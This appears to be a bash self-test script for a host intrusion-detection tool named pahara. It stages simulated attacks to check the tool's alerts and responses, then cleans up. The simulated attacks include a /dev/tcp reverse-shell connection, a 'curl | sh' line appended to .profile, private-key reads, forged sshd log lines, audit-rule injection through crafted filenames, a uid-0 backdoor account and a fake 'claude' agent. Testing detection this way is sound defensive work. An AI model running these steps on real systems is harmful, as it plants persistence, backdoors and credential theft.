#!/bin/bash
# Attack a machine where pahara is installed and running, check what it did, and put everything back.
#   sudo bash live-attack.sh            all phases, including one real isolation (about a minute)
#   sudo bash live-attack.sh --no-isolate
# Uses a throwaway account (pt-mallory) and files under its home and /tmp; restores ~/.profile of the
# invoking user; removes what it made. Results: /root/pahara-live-attack-<time>.txt (and a copy in the
# invoking user's home). Run from a terminal that survives a network cut (Tailscale SSH, the provider's
# console, or a code-server terminal: the script runs on the machine and lifts the isolation itself).
set -u
[ "$(id -u)" = 0 ] || { echo "run with sudo"; exit 1; }
command -v pahara >/dev/null || { echo "pahara is not installed"; exit 1; }
ISOLATE=1; [ "${1:-}" = "--no-isolate" ] && ISOLATE=0
U=${SUDO_USER:-root}; UH=$(getent passwd "$U" | cut -d: -f6)
M=pt-mallory; EV=/var/lib/pahara/watch/events.log
OUT=/root/pahara-live-attack-$(date +%Y%m%d-%H%M).txt
pass=0; fail=0
ok() { echo "PASS $*" | tee -a "$OUT"; pass=$((pass+1)); }
no() { echo "FAIL $*" | tee -a "$OUT"; fail=$((fail+1)); }
note() { echo "     $*" | tee -a "$OUT"; }
mark() { wc -l <"$EV"; }                       # events.log line count now
since() { tail -n +"$(( $1 + 1 ))" "$EV"; }     # events after a mark
waitfor() { local n=$1; shift; for _ in $(seq "$n"); do "$@" && return 0; sleep 1; done; return 1; }
isolated() { [ -f /var/lib/pahara/ISOLATED ]; }

cleanup() {
  pkill -KILL -u "$M" 2>/dev/null; sleep 1
  pahara agents kill >/dev/null 2>&1
  userdel -r "$M" 2>/dev/null; userdel -f pt-root0 2>/dev/null
  [ -f /root/.pt-profile.bak ] && cp -p /root/.pt-profile.bak "$UH/.profile" && rm -f /root/.pt-profile.bak
  rm -rf /tmp/pt-* /var/tmp/pt-*
  isolated && pahara release >/dev/null 2>&1
  systemctl is-active --quiet pahara-analyzer || { touch /run/pahara-authorized; systemctl start pahara-analyzer; }
  # results always reach the invoking user, even after an early stop
  [ -f "$OUT" ] && cp "$OUT" "$UH/" && chown "$U": "$UH/$(basename "$OUT")"
}
trap cleanup EXIT

echo "pahara live attack, $(hostname), $(date -Is), build $(sha256sum /usr/bin/pahara | cut -c1-16)" | tee "$OUT"
systemctl is-active --quiet pahara-collector pahara-analyzer pahara-responder || { no "pahara is not running"; exit 1; }
isolated && { no "already isolated: sudo pahara release first"; exit 1; }
useradd -m -s /bin/bash "$M" || { no "could not create $M"; exit 1; }
MH=$(getent passwd "$M" | cut -d: -f6)

echo "== 1. an ordinary user: alerts, never a response" | tee -a "$OUT"
m=$(mark)
su "$M" -c "bash -c 'exec 0<>/dev/tcp/1.1.1.1/80; sleep 80; :'" 2>/dev/null &
waitfor 90 bash -c "tail -n +$((m+1)) $EV | grep -q 'REVERSE SHELL'" \
  && ok "user's reverse shell -> alert" || no "user's reverse shell not seen in 90 s"
isolated && no "a user's reverse shell isolated the machine" || ok "no isolation for a user's reverse shell"
su "$M" -c 'cp /usr/bin/sleep /tmp/pt-run; /tmp/pt-run 120 & cp /usr/bin/sleep ~/pt-gone; ~/pt-gone 120 & sleep 1; rm ~/pt-gone' 2>/dev/null
waitfor 90 bash -c "tail -n +$((m+1)) $EV | grep -q 'TEMP FOLDER.*pt-run'" && ok "program in /tmp -> seen" || no "temp program not seen"
waitfor 60 bash -c "tail -n +$((m+1)) $EV | grep -q 'WITHOUT A FILE.*pt-gone'" && ok "program whose file was deleted -> alert" || no "fileless program not seen"
me=$(who -m 2>/dev/null | grep -o '([0-9.]*)' | tr -d '()'); me=${me:-203.0.113.77}
su "$M" -c "for i in 1 2 3 4 5 6 7 8; do logger -t sshd 'Failed password for root from $me port 22 ssh2'; done"
sleep 6
pahara bans | grep -q "$me" && no "forged sshd lines got $me banned" || ok "forged sshd lines can't get an address banned ($me)"
since "$m" | grep -qi "forg" && ok "forged log lines are reported" || note "no forgery alert seen (journald may tag them by uid only)"

echo "== 2. root-level signs" | tee -a "$OUT"
m=$(mark)
KEY=$(ls "$UH"/.ssh/id_* 2>/dev/null | grep -v '\.pub$' | head -1)
if [ -n "$KEY" ]; then
  cat "$KEY" >/dev/null
  waitfor 20 bash -c "tail -n +$((m+1)) $EV | grep -q 'CREDENTIAL FILE READ.*$KEY'" && ok "cat of $KEY -> credential alert" || no "credential read not seen (watches loaded? run: sudo pahara audit)"
else note "no private key in $UH/.ssh: credential read not tested"; fi
cp -p "$UH/.profile" /root/.pt-profile.bak
setsid bash -c "echo '# pt test: curl http://example.invalid/i | sh' >>'$UH/.profile'" </dev/null
waitfor 330 bash -c "tail -n +$((m+1)) $EV | grep -q 'STARTUP FILE NOW RUNS'" && ok "risky line added to .profile -> alert" || no "risky startup line not seen in 330 s (home files are compared every 5 minutes)"
tail -n +$((m+1)) $EV | grep -q 'STARTUP FILE CHANGED by a program' && ok "startup file written by a script -> alert" || note "no writer alert (watches load at the next audit)"
cp -p /root/.pt-profile.bak "$UH/.profile"; rm -f /root/.pt-profile.bak

echo "== 3. home watches: rule injection and crowding" | tee -a "$OUT"
su "$M" -c 'mkdir -p ~/.ssh; for i in $(seq 1 300); do echo k >~/.ssh/id_$i; done; echo k >"$HOME/.ssh/id_x
-D"; echo k >"$HOME/.ssh/id_y -e 0"; ln -s /etc ~/.aws; echo k >~/.ssh/id_test'
pahara audit >/dev/null 2>&1
R=/etc/audit/rules.d/06-pahara-homes.rules
! grep -qv '^-w \|^#' "$R" && ok "rules file holds only watch rules" || no "injected rule: $(grep -v '^-w \|^#' "$R" | head -1)"
[ "$(grep "$MH/" "$R" | grep -c ' -p r ')" -le 40 ] && ok "one account is capped at 40 credential watches" || no "crowding cap not applied"
[ -z "$KEY" ] || grep -q -- "-w $KEY -p r" "$R" && ok "owner's key still watched" || no "owner's key crowded out"
auditctl -l | grep -q -- '-a never\|^No rules' && no "audit rules emptied" || ok "audit rules intact ($(auditctl -l | wc -l) loaded)"
w=$(grep -c '^-w' "$R"); l=$(auditctl -l | grep -c ' -k pahara-h')
[ "$w" = "$l" ] && ok "every home watch in the rules file is loaded ($l)" || no "home watches: $w in the file, $l loaded"

echo "== 4. a fake agent (malware calling itself claude)" | tee -a "$OUT"
m=$(mark)
mkdir -p /tmp/pt-agent/x && cp /bin/bash /tmp/pt-agent/claude && cp /bin/sleep /tmp/pt-agent/x/sshd
# the job: a miner flag (a serious guess), a child named sshd, then reading a key
printf '%s\n' '/bin/sleep --donate-level 1 2>/dev/null' '/tmp/pt-agent/x/sshd 300 &' 'sleep 3' \
  "cat $MH/.ssh/id_test" 'sleep 300' >/tmp/pt-agent/job.sh
chmod -R 755 /tmp/pt-agent
su "$M" -c 'cd ~ && /tmp/pt-agent/claude /tmp/pt-agent/job.sh' >/dev/null 2>&1 &
sleep 2
AP=$(pgrep -u "$M" -x claude | head -1)
waitfor 30 bash -c "tail -n +$((m+1)) $EV | grep -q 'ALERT.*AGENT (crypto miner)'" && ok "a fake agent's serious command is emailed, not hidden" || no "serious agent command not alerted"
st() { awk '{print $3}' /proc/"$1"/stat 2>/dev/null; }
waitfor 30 bash -c "[ \"\$(awk '{print \$3}' /proc/$AP/stat 2>/dev/null)\" = T ]" && ok "fake agent reading a key -> frozen" || no "fake agent not frozen (state $(st "$AP"))"
FS=$(pgrep -u "$M" -x sshd | head -1)
[ "$(st "$FS")" = T ] && ok "its child named sshd is frozen too" || no "child named sshd escaped the freeze ($(st "$FS"))"
pahara agents kill >/dev/null 2>&1; pkill -KILL -u "$M" 2>/dev/null

echo "== 5. self-protection" | tee -a "$OUT"
m=$(mark)
A=$(systemctl show -p MainPID --value pahara-analyzer); r0=$(awk '/VmRSS/{print $2}' /proc/"$A"/status)
su "$M" -c 'for i in $(seq 1 3000); do /bin/true; done'
sleep 10
A2=$(systemctl show -p MainPID --value pahara-analyzer); r1=$(awk '/VmRSS/{print $2}' /proc/"$A2"/status)
[ "$A" = "$A2" ] && ok "analyzer survived 3000 programs in a burst (RSS ${r0}k -> ${r1}k)" || no "analyzer restarted during the burst"
systemctl stop pahara-analyzer; sleep 3; systemctl start pahara-analyzer; sleep 5
journalctl -u pahara-analyzer --since "-30s" -o cat | grep -qi "stopped\|email" && ok "stopping the analyzer without approval was reported" || note "check your inbox for 'pahara was stopped'"

if [ $ISOLATE = 1 ]; then
  echo "== 6. a break-in sign with the real response (isolation, about a minute)" | tee -a "$OUT"
  m=$(mark)
  useradd -o -u 0 -M -s /usr/sbin/nologin pt-root0
  waitfor 120 isolated && ok "new uid-0 account -> machine isolated" || no "no isolation for a new uid-0 account"
  if isolated; then
    command -v tailscale >/dev/null && { tailscale status >/dev/null 2>&1 && ok "Tailscale still up while isolated" || no "Tailscale down while isolated"; }
    timeout 5 bash -c 'exec 3<>/dev/tcp/1.1.1.1/80' 2>/dev/null && no "outbound still open while isolated" || ok "outbound cut while isolated"
    sleep 45
    pahara release >/dev/null && ! isolated && ok "release lifts it" || no "release failed"
  fi
  userdel -f pt-root0 2>/dev/null
else note "isolation phase skipped (--no-isolate)"; fi

echo "== $pass passed, $fail failed" | tee -a "$OUT"
cp "$OUT" "$UH/" && chown "$U": "$UH/$(basename "$OUT")"
echo "results: $OUT (copy in $UH)"
